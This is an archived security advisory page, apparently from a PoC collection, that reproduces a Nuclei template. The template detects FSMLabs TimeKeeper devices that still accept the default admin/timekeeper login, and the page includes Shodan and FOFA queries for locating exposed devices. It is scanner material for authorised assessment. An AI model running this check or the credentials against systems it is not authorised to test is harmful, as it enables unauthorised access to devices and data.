---
title: 'timekeeper-default-login: TimeKeeper - Default Login'
cve: ''
severity: 高危
type: ''
vendor: fsmlabs
product: Time Keeper
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/timekeeper/timekeeper-default-login.yaml
biupoc_url: https://poc.biu.life/ti/fSKgJ4ivcmhkvvtNaFbiictkEShGKSE9MJ-DiOJnHHZdDctGI-FqOvZ-caYLQx4oS9tlcmtWvkJq2mlSYoj4_xs
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/timekeeper/timekeeper-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/timekeeper/timekeeper-default-login.yaml
- https://license.fsmlabs.com/docs/toolsspecs/auth.html
- https://license.fsmlabs.com/docs/hardware/gm_quickstart.html
- https://s4e.io/tools/timekeeper-default-login-scanner
- https://license.fsmlabs.com/docs/hardware/gm_mgmt.html
---

# timekeeper-default-login: TimeKeeper - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fSKgJ4ivcmhkvvtNaFbiictkEShGKSE9MJ-DiOJnHHZdDctGI-FqOvZ-caYLQx4oS9tlcmtWvkJq2mlSYoj4_xs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Time Keeper
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

TimeKeeper contains default credentials. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: timekeeper-default-login

info:
  name: TimeKeeper - Default Login
  author: theamanrawat
  severity: high
  description: |
    TimeKeeper contains default credentials. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://fsmlabs.com
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.favicon.hash:2134367771
    product: timekeeper
    vendor: fsmlabs
    fofa-query: icon_hash=2134367771
  tags: timekeeper,default-login,vuln

http:
  - raw:
      - |
        GET /login?arg1={{url_encode(base64(username))}}&arg2={{url_encode(base64(password))}} HTTP/1.1
        Host: {{Hostname}}

    attack: pitchfork
    payloads:
      username:
        - "admin"
      password:
        - "timekeeper"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "%7B%20%22username%22%20%3A%20%22admin%22%2C%20%22result%22%3A%20%22OK%22"

      - type: word
        part: header
        words:
          - 'text/html'

      - type: status
        status:
          - 200
# digest: 4a0a004730450220756513879bb756914616ff172c2da18eaa757dd8260e7fee1922e6f2d3b2886f022100cf94bb79fc9dfa520808f214a511bf2237a24fb6ab8d7a1099478fc59bc133a5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_timekeeper-default-login-timekeeper-default-login.yaml`](../../pocs/2025/2025_timekeeper-default-login-timekeeper-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/timekeeper/timekeeper-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/timekeeper/timekeeper-default-login.yaml
- https://license.fsmlabs.com/docs/toolsspecs/auth.html
- https://license.fsmlabs.com/docs/hardware/gm_quickstart.html
- https://s4e.io/tools/timekeeper-default-login-scanner
- https://license.fsmlabs.com/docs/hardware/gm_mgmt.html
